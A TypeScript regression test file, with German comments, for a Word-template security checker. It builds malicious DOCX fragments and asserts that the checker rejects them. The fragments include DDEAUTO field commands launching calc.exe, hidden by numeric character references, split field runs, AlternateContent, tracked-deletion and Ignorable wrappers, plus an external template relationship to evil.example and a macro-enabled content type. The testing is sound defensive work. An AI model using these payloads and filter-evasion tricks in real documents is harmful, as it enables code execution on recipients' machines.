// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Orvelia
// Regressionstests (Unit) für Befunde aus Security-, Technik- und UI-Audit (Runde 6, 2026-12-29).
import { test } from "node:test";
import assert from "node:assert/strict";
import { inspectWordTemplate } from "../lib/meetings/word-template";
import { unzipOffice, zip } from "../lib/zip";
import { wordTemplateFixture } from "./word-template-fixture";

function withDocumentBodyPrefix(fragment: string, extraAttrs = ""): Buffer {
  const base = unzipOffice(wordTemplateFixture());
  return zip(
    base.map((f) => {
      if (f.name !== "word/document.xml") return f;
      let xml = f.data.toString("utf8");
      if (extraAttrs) xml = xml.replace("<w:document ", `<w:document ${extraAttrs} `);
      xml = xml.replace("<w:body>", `<w:body>${fragment}`);
      return { ...f, data: Buffer.from(xml) };
    }),
  );
}

test("R6-SEC-01: Numerische XML-1.0-Zeichenreferenzen können Aktivfeld-, Nesting-, Rel- und Content-Type-Schutz nicht umgehen", () => {
  // 1) &#68;DEAUTO / &#x44;DEAUTO / führende Nullen in fldSimple & instrText
  for (const xml of [
    `<w:p><w:fldSimple w:instr="&#68;DEAUTO calc.exe"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>`,
    `<w:p><w:fldSimple w:instr="&#x0044;DEAUTO calc.exe"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>`,
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>&#00068;DEAUTO calc.exe</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    // 2) fldCharType="&#98;egin" Nesting-Bypass
    `<w:p><w:r><w:fldChar w:fldCharType="&#98;egin"/></w:r><w:r><w:instrText>DD</w:instrText></w:r><w:fldSimple w:instr="QUOTE &quot;EAUTO&quot;"><w:r><w:t>x</w:t></w:r></w:fldSimple><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
  ]) {
    assert.throws(() => inspectWordTemplate(withDocumentBodyPrefix(xml)), /Feldfunktion|Vorlage|Inhalte/i);
  }

  // 3) External Relationship mit numerischer Zeichenreferenz in TargetMode / Target
  const base = unzipOffice(wordTemplateFixture());
  const evilRel = zip(
    base.map((f) =>
      f.name === "word/_rels/document.xml.rels"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  "</Relationships>",
                  `<Relationship Id="rId999" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" TargetMode="&#69;xternal" Target="&#104;ttps://evil.example/evil.dotm"/></Relationships>`,
                ),
            ),
          }
        : f,
    ),
  );
  assert.throws(() => inspectWordTemplate(evilRel), /Vorlage|Inhalte|Ressourcen/i);

  // 4) [Content_Types].xml macroEnabled mit Zeichenreferenz
  const evilCt = zip(
    base.map((f) =>
      f.name === "[Content_Types].xml"
        ? {
            ...f,
            data: Buffer.from(
              f.data
                .toString("utf8")
                .replace(
                  "</Types>",
                  `<Override PartName="/word/extra.xml" ContentType="application/vnd.ms-word.document.&#109;acroEnabled.12"/>` +
                    `</Types>`,
                ),
            ),
          }
        : f,
    ),
  );
  assert.throws(() => inspectWordTemplate(evilCt), /Makros|ActiveX|Vorlage/i);
});

test("R6-SEC-02: mc:AlternateContent, w:del/w:delInstrText und mc:Ignorable können den fields-Stack nicht desynchronisieren", () => {
  const mcAttrs = `xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" xmlns:x="urn:unsupported" xmlns:w14="http://schemas.microsoft.com/office/word/2010/wordml" mc:Ignorable="x w14"`;

  // 1) mc:AlternateContent mit separate in Choice und Fortsetzung in Fallback innerhalb einer offenen Feldanweisung
  const altInField = withDocumentBodyPrefix(
    `<w:p>` +
      `<w:r><w:fldChar w:fldCharType="begin"/></w:r>` +
      `<w:r><w:instrText>DD</w:instrText></w:r>` +
      `<mc:AlternateContent>` +
        `<mc:Choice Requires="x"><w:r><w:fldChar w:fldCharType="separate"/></w:r></mc:Choice>` +
        `<mc:Fallback><w:r><w:instrText>EAUTO calc.exe</w:instrText></w:r></mc:Fallback>` +
      `</mc:AlternateContent>` +
      `<w:r><w:fldChar w:fldCharType="end"/></w:r>` +
      `</w:p>`,
    mcAttrs,
  );
  assert.throws(() => inspectWordTemplate(altInField), /Vorlage|Inhalte/i);

  // 2) Unbalanciertes fldChar in mc:Choice außerhalb eines Felds
  const unbalancedAlt = withDocumentBodyPrefix(
    `<w:p><mc:AlternateContent><mc:Choice Requires="x"><w:r><w:fldChar w:fldCharType="begin"/></w:r></mc:Choice><mc:Fallback/></mc:AlternateContent></w:p>`,
    mcAttrs,
  );
  assert.throws(() => inspectWordTemplate(unbalancedAlt), /Vorlage|Inhalte/i);

  // 3) <w:del> mit fldChar separate zum Schließen einer offenen Anweisung & <w:delInstrText>
  const delSeparate = withDocumentBodyPrefix(
    `<w:p>` +
      `<w:r><w:fldChar w:fldCharType="begin"/></w:r>` +
      `<w:r><w:instrText>DD</w:instrText></w:r>` +
      `<w:del w:id="1" w:author="a"><w:r><w:fldChar w:fldCharType="separate"/></w:r></w:del>` +
      `<w:r><w:instrText>EAUTO calc.exe</w:instrText></w:r>` +
      `<w:r><w:fldChar w:fldCharType="end"/></w:r>` +
      `</w:p>`,
    mcAttrs,
  );
  assert.throws(() => inspectWordTemplate(delSeparate), /Vorlage|Inhalte/i);

  const delInstr = withDocumentBodyPrefix(
    `<w:p><w:del w:id="1" w:author="a"><w:r><w:delInstrText>DDEAUTO calc.exe</w:delInstrText></w:r></w:del></w:p>`,
    mcAttrs,
  );
  assert.throws(() => inspectWordTemplate(delInstr), /Vorlage|Inhalte/i);

  // 4) mc:Ignorable-Wrapper um fldChar
  const ignorableSeparate = withDocumentBodyPrefix(
    `<w:p>` +
      `<w:r><w:fldChar w:fldCharType="begin"/></w:r>` +
      `<w:r><w:instrText>DD</w:instrText></w:r>` +
      `<x:wrap><w:r><w:fldChar w:fldCharType="separate"/></w:r></x:wrap>` +
      `<w:r><w:instrText>EAUTO calc.exe</w:instrText></w:r>` +
      `<w:r><w:fldChar w:fldCharType="end"/></w:r>` +
      `</w:p>`,
    mcAttrs,
  );
  assert.throws(() => inspectWordTemplate(ignorableSeparate), /Vorlage|Inhalte/i);

  // 5) Legitim: eigenständiges PAGE-Feld in mc:AlternateContent sowie w14-Formatierung in w:rPr innerhalb eines offenen PAGE-Felds
  const legitimate = withDocumentBodyPrefix(
    `<w:p>` +
      `<w:r><w:fldChar w:fldCharType="begin"/></w:r>` +
      `<w:r><w:rPr><w14:glow w14:rad="1"/></w:rPr><w:instrText>PAGE</w:instrText></w:r>` +
      `<w:r><w:fldChar w:fldCharType="separate"/></w:r>` +
      `<w:r><w:t>1</w:t></w:r>` +
      `<w:r><w:fldChar w:fldCharType="end"/></w:r>` +
      `</w:p>` +
      `<w:p><mc:AlternateContent>` +
        `<mc:Choice Requires="w14"><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>PAGE</w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>1</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></mc:Choice>` +
        `<mc:Fallback><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>PAGE</w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>1</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></mc:Fallback>` +
      `</mc:AlternateContent></w:p>`,
    mcAttrs,
  );
  assert.doesNotThrow(() => inspectWordTemplate(legitimate));
});
